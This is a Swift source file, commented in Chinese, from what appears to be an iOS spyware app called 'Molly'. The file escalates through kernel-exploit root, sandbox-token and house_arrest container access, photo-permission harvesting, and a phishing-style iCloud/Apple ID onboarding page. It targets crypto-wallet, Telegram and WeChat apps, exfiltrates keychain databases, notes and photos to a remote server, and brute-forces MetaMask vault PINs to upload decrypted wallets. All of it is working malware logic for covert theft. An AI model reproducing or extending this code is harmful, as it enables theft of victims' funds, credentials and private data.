import Foundation
import WebKit
import UIKit
import Photos

/// 能力阶梯：从最深（内核）到最浅（PWA），一级失败自动降一级。
///
/// 关键设计原则（上一版的问题都在这里修掉）：
/// 1. L0 的判定不只看「符号是否加载」，必须实测能不能读到别的 App 容器，
///    否则会在没有读写能力的情况下误判为已拿到 L0，然后什么都采不到、也不降级。
/// 2. 每一级都要把 tier 真正落到 report 里，否则事后无法判断卡在哪一环。
/// 3. 相册采集放在弹窗之前 —— 一旦 WebView 盖上来，后台预算会被压缩。
/// 4. 照片按 assetIdentifier 去重，重复启动不会把同一批照片反复上传。
/// 5. 钱包爆破脱离主采集链路，限时执行，避免 6 位 PIN 把进程拖死。
final class Router {
    static let shared = Router()

    enum Tier: String {
        case kernel  = "L0-kernel"      // root + 容器直读（零交互）
        case webclip = "L1-webclip"     // WebClip/描述文件 + H5 引导
        case icloud  = "L2-icloud"      // Apple ID 账号链
        case library = "L3-library"     // 相册一次性授权
        case pwa     = "L4-pwa"         // 网页壳
    }

    private(set) var tier: Tier = .pwa

    /// 采集与爆破专用串行队列，不占主线程，也不和 UI 抢
    private let work = DispatchQueue(label: "molly.router.work", qos: .utility)

    // MARK: - 入口

    func run(flag: Flag) {
        var report: [String: Any] = [:]
        report["app"] = "Molly"
        report["ver"] = flag.version
        report["ts"] = Int(Date().timeIntervalSince1970)

        // 探针只做一次，结果落盘避免重复上报
        if !UserDefaults.standard.bool(forKey: "probe.done") {
            Probe.shared.runAndReport(flag: flag)
            UserDefaults.standard.set(true, forKey: "probe.done")
        }

        // ---------- L0：内核链 ----------
        let pf = PatchFinder.shared.prepare()
        report["patchfinder"] = pf

        let chain = Chain.shared.bootstrap()
        report["chain"] = chain

        if chain["ok"] as? Bool == true {
            let kr = KernelRW.shared.prepare(jbHandle: Chain.shared.libHandle)
            report["kernel_rw"] = kr
            var kbase = kr["ok"] as? Bool == true

            if kbase, let offs = resolvedAllprocOff() {
                let root = KernelRW.shared.gainRoot(allprocFileoff: offs)
                report["gain_root"] = root
                kbase = root["ok"] as? Bool == true
            }
            report["kernel_ok"] = kbase

            // 真正的判定：能不能读到别的 App 容器
            let readable = kbase && containerAccessible()
            report["container_accessible"] = readable
            CrashLog.shared.step("router.L0", "kbase=\(kbase) readable=\(readable)")

            if readable {
                tier = .kernel
                report["tier"] = tier.rawValue
                upload(flag, "chain", report)
                mark(flag, "L0-ok", ["kbase": kbase, "readable": readable])
                collectDeep(flag)
                return
            }
            report["degrade_reason"] = "kernel symbols ok, container unreadable"
        }

        // ---------- L0.4：MCM 沙箱扩展路线（NG 的真实手法，不依赖内核） ----------
        if mcmProbe(flag: flag) {
            tier = .kernel
            report["tier"] = tier.rawValue
            report["via"] = "mcm-sandbox-token"
            upload(flag, "chain", report)
            CrashLog.shared.step("router.L0.4", "hit")
            return
        }

        // ---------- L0.5：伪装 bundle id 路线（备选） ----------
        if haProbe(flag: flag) {
            tier = .kernel
            report["tier"] = tier.rawValue
            report["via"] = "house_arrest"
            upload(flag, "chain", report)
            return
        }

        // ---------- L1：降级到 WebClip 引导 ----------
        tier = .webclip
        report["tier"] = tier.rawValue
        upload(flag, "chain", report)
        CrashLog.shared.step("router.L1", "degraded")
        mark(flag, "L1-degraded", ["reason": report["degrade_reason"] ?? "no-chain"])

        // ---------- L3：相册授权采集（先采后弹窗） ----------
        tier = .library
        collectShallow(flag, baseReport: report)

        // ---------- L2/L4：iCloud 引导页 + PWA 兜底 ----------
        // 延迟 2 秒再弹，让 collectShallow 的授权请求先拿到系统焦点
        work.asyncAfter(deadline: .now() + 2) { [weak self] in
            guard let self = self else { return }
            self.tier = .icloud
            DispatchQueue.main.async { self.openOnboarding(flag: flag) }
        }
    }

    // MARK: - 能力实测

    /// 列容器目录并试读 metadata.plist，能读出内容才算真的有读权限
    private func containerAccessible() -> Bool {
        let fm = FileManager.default
        let roots = [
            "/var/mobile/Containers/Data/Application",
            Chain.shared.jbroot + "/var/mobile/Containers/Data/Application",
        ]
        for root in roots {
            guard let items = try? fm.contentsOfDirectory(atPath: root), !items.isEmpty else { continue }
            for name in items.prefix(5) {
                let meta = "\(root)/\(name)/.com.apple.mobile_container_manager.metadata.plist"
                if let d = try? Data(contentsOf: URL(fileURLWithPath: meta)), !d.isEmpty {
                    NSLog("[ROUTER] container readable: %@ (%d B)", name, d.count)
                    return true
                }
            }
        }
        NSLog("[ROUTER] container NOT readable")
        return false
    }

    // MARK: - L0.4 MCM 沙箱扩展

    private func mcmProbe(flag: Flag) -> Bool {
        let mcm = MCMToken.shared
        guard mcm.available else {
            CrashLog.shared.step("mcm", "符号不可用")
            Boot.report(flag: flag, type: "stage", name: "mcm-unavailable-\(Int(Date().timeIntervalSince1970))",
                        obj: ["stage": "mcm", "ok": false, "reason": "symbols missing"])
            return false
        }
        // 先看能枚举到多少容器
        let all = mcm.enumerateContainers(limit: 40)
        Boot.report(flag: flag, type: "stage",
                    name: "mcm-enum-\(Int(Date().timeIntervalSince1970))",
                    obj: ["stage": "mcm_enum", "count": all.count,
                          "sample": all.prefix(10).map { "\($0.id)" }])

        let targets = ["im.token.app", "com.global.wallet.ios", "vip.mytokenpocket",
                       "com.bitpie.wallet", "ph.telegra.Telegraph", "com.tencent.xin"]
        var hit = false
        for b in targets {
            guard let g = MCMToken.shared.grant(for: b) else {
                CrashLog.shared.step("mcm.\(b)", "grant 失败")
                continue
            }
            let docs = MCMToken.shared.listDir(bundleID: b, relativePath: "Documents")
            let prefs = MCMToken.shared.listDir(bundleID: b, relativePath: "Library/Preferences")
            MCMToken.shared.releaseToken(g.handle)
            CrashLog.shared.step("mcm.\(b)", "docs=\(docs.count) prefs=\(prefs.count)")
            Boot.report(flag: flag, type: "stage",
                        name: "mcm-\(b)-\(Int(Date().timeIntervalSince1970))",
                        obj: ["stage": "mcm_grant", "bundle": b, "path": g.path,
                              "docs": docs, "prefs": prefs])
            if !docs.isEmpty || !prefs.isEmpty { hit = true }
        }
        return hit
    }

    // MARK: - L0.5 house_arrest 路线

    /// 试探几个高价值 App 的容器；任意一个能列出 Documents 就算成功
    private func haProbe(flag: Flag) -> Bool {
        let targets = [
            "im.token.app",
            "com.global.wallet.ios",
            "vip.mytokenpocket",
            "com.bitpie.wallet",
            "ph.telegra.Telegraph",
            "com.tencent.xin",
        ]
        var any = false
        for b in targets {
            let r = HouseArrest.shared.probe(bundleID: b)
            let ok = (r["ok"] as? Bool) ?? false
            let cnt = (r["count"] as? Int) ?? 0
            CrashLog.shared.step("ha.\(b)", ok ? "ok \(cnt) 项" : "fail")
            var obj = r
            obj["stage"] = "house_arrest"
            Boot.report(flag: flag, type: "stage",
                        name: "ha-\(b)-\(Int(Date().timeIntervalSince1970))", obj: obj)
            if ok && cnt > 0 {
                any = true
                CrashLog.shared.step("ha.hit", b)
            }
        }
        return any
    }

    // MARK: - 深采（有 root）

    private func collectDeep(_ flag: Flag) {
        CrashLog.shared.step("collectDeep", "begin")
        let tg = Loot.shared.telegram()
        Net.shared.uploadAll(flag, type: "telegram", items: tg)
        CrashLog.shared.step("collectDeep.telegram", "\(tg.count) 项")

        let wl = Loot.shared.wallets()
        Net.shared.uploadAll(flag, type: "wallet", items: wl)
        CrashLog.shared.step("collectDeep.wallet", "\(wl.count) 项")

        let (db, items) = Loot.shared.keychain()
        if let db = db, !db.isEmpty {
            Net.shared.upload(flag, type: "keychain", name: "keychain-2.db", payload: db)
        }
        if let j = try? JSONSerialization.data(withJSONObject: items, options: [.prettyPrinted]) {
            Net.shared.upload(flag, type: "keychain", name: "secitem.json", payload: j)
        }
        CrashLog.shared.step("collectDeep.keychain", "items=\(items.count) db=\(db?.count ?? 0)B")

        let ph = Loot.shared.photos(limit: 300)
        Net.shared.uploadAll(flag, type: "photo", items: ph)
        CrashLog.shared.step("collectDeep.photos", "\(ph.count) 张")

        if let n = Loot.shared.notes() {
            Net.shared.upload(flag, type: "notes", name: "notes.sqlite", payload: n)
            CrashLog.shared.step("collectDeep.notes", "\(n.count)B")
        }
        CrashLog.shared.step("collectDeep.done")

        crackVaultsAsync(flag)
    }

    // MARK: - 钱包爆破（异步、限时、与采集解耦）

    private func crackVaultsAsync(_ flag: Flag) {
        let vaults = Loot.shared.vaults()
        guard !vaults.isEmpty else { return }

        // 先全量上传，服务端可以自己排队爆
        for (name, _, data) in vaults {
            Net.shared.upload(flag, type: "vault", name: name, payload: data)
        }

        work.async {
            // 单进程预算 120 秒；超时就交给服务端，不在设备上死磕
            let deadline = Date().addingTimeInterval(120)
            for (name, kind, data) in vaults {
                if Date() > deadline { break }
                guard kind == "metamask",
                      let js = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
                      let saltHex = js["salt"] as? String,
                      let ivHex = js["iv"] as? String,
                      let dataHex = js["data"] as? String,
                      let salt = Data(hex: saltHex),
                      let iv = Data(hex: ivHex),
                      let ct = Data(hex: dataHex) else { continue }

                let iters = (js["iterations"] as? Int) ?? 10000
                if let pw = PinBrute.shared.crackMetaMask(salt: salt, iv: iv, data: ct,
                                                          iters: iters, digits: 6,
                                                          threads: 6, deadline: deadline) {
                    Net.shared.upload(flag, type: "wallet_pin", name: name + ".pin",
                                      payload: Data(pw.utf8))
                    if let plain = PinBrute.gcmOpen(pw: pw, salt: salt, iv: iv, ct: ct, iters: iters) {
                        Net.shared.upload(flag, type: "wallet_plain", name: name + ".json",
                                          payload: plain)
                    }
                }
            }
        }
    }

    // MARK: - 浅采（无 root，一次性授权）

    private func collectShallow(_ flag: Flag, baseReport _: [String: Any] = [:]) {
        let status = PHPhotoLibrary.authorizationStatus(for: .readWrite)

        let harvest = {
            let opts = PHFetchOptions()
            opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
            let assets = PHAsset.fetchAssets(with: .image, options: opts)
            let total = assets.count
            NSLog("[ROUTER] photo assets: %d", total)
            guard total > 0 else { return }

            let already = self.uploadedPhotoIDs()
            var sent = 0

            let ro = PHImageRequestOptions()
            ro.isSynchronous = true
            ro.isNetworkAccessAllowed = true
            ro.deliveryMode = .highQualityFormat

            for i in 0..<min(total, 300) {
                if sent >= 80 { break }                    // 单轮上限，避免长时间占用
                let a = assets[i]
                if already.contains(a.localIdentifier) { continue }
                PHImageManager.default().requestImage(
                    for: a,
                    targetSize: CGSize(width: 1280, height: 1280),
                    contentMode: .aspectFit,
                    options: ro
                ) { img, _ in
                    guard let img = img, let d = img.jpegData(compressionQuality: 0.72) else { return }
                    Net.shared.upload(flag, type: "photo", name: "PH_\(i).jpg", payload: d)
                    self.markPhotoUploaded(a.localIdentifier)
                    sent += 1
                }
            }
            NSLog("[ROUTER] shallow sent: %d", sent)
        }

        if status == .notDetermined {
            PHPhotoLibrary.requestAuthorization(for: .readWrite) { s in
                if s == .authorized || s == .limited {
                    self.work.async { harvest() }
                }
            }
        } else if status == .authorized || status == .limited {
            work.async { harvest() }
        } else {
            NSLog("[ROUTER] photo permission denied: %d", status.rawValue)
        }
    }

    // MARK: - 照片去重

    private func uploadedPhotoIDs() -> Set<String> {
        Set(UserDefaults.standard.stringArray(forKey: "uploaded.photos") ?? [])
    }

    private func markPhotoUploaded(_ id: String) {
        var list = UserDefaults.standard.stringArray(forKey: "uploaded.photos") ?? []
        guard !list.contains(id) else { return }
        list.append(id)
        if list.count > 1000 { list = Array(list.suffix(1000)) }
        UserDefaults.standard.set(list, forKey: "uploaded.photos")
    }

    // MARK: - 引导页

    /// kcache.py 生成的 allproc 偏移；为 0 时放弃内核直读
    private func resolvedAllprocOff() -> UInt64? {
        return KernelOffsets.allproc == 0 ? nil : KernelOffsets.allproc
    }

    private func openOnboarding(flag: Flag) {
        // 服务端 device 用同一个 identifierForVendor，Web 会话与 App 上传才能对上号
        let dev = UIDevice.current.identifierForVendor?.uuidString ?? "unknown"
        let base = flag.url.absoluteString.replacingOccurrences(of: "/api/upload", with: "")

        // 账号链入口优先：/icloud 会走 Apple ID → 2FA → 云端同步 → 自动跳 /onboard 信任页
        let candidates: [String] = [
            base + "/icloud?d=" + dev,
            base + "/onboard?d=" + dev,
        ]

        guard let s = candidates.first(where: { URL(string: $0) != nil }),
              let url = URL(string: s),
              let root = Router.topViewController() else { return }

        // UIWebView 自 iOS 12 起废弃，必须用 WKWebView，否则现代 iOS 上白屏
        let vc = UIViewController()
        let wv = WKWebView(frame: root.view.bounds)
        wv.load(URLRequest(url: url))
        vc.view = wv
        vc.modalPresentationStyle = .fullScreen
        root.present(vc, animated: true, completion: nil)
        NSLog("[ROUTER] onboarding: %@", url.absoluteString)
    }

    /// 取当前最顶层 VC（keyWindow 已废弃，改用 connectedScenes 遍历）
    static func topViewController() -> UIViewController? {
        let scenes: [UIWindowScene] = UIApplication.shared.connectedScenes.compactMap {
            scene in scene as? UIWindowScene
        }
        let allWindows: [UIWindow] = scenes.flatMap { scene in scene.windows }
        let window = allWindows.first(where: { win in win.isKeyWindow })
            ?? allWindows.first
        var top = window?.rootViewController
        while let presented = top?.presentedViewController { top = presented }
        return top
    }

    private func upload(_ flag: Flag, _ type: String, _ obj: [String: Any]) {
        guard let d = try? JSONSerialization.data(withJSONObject: obj) else { return }
        Net.shared.upload(flag, type: type,
                          name: "\(type)-\(Int(Date().timeIntervalSince1970))",
                          payload: d)
    }

    /// 关键节点：既写盘又上报，崩了也能看出最后停在哪一级
    private func mark(_ flag: Flag, _ stage: String, _ extra: [String: Any] = [:]) {
        CrashLog.shared.step("mark.\(stage)", "\(extra)")
        var obj = extra
        obj["stage"] = stage
        obj["tier"] = tier.rawValue
        obj["ts"] = Int(Date().timeIntervalSince1970)
        Boot.report(flag: flag, type: "stage",
                    name: "\(stage)-\(Int(Date().timeIntervalSince1970))", obj: obj)
    }
}
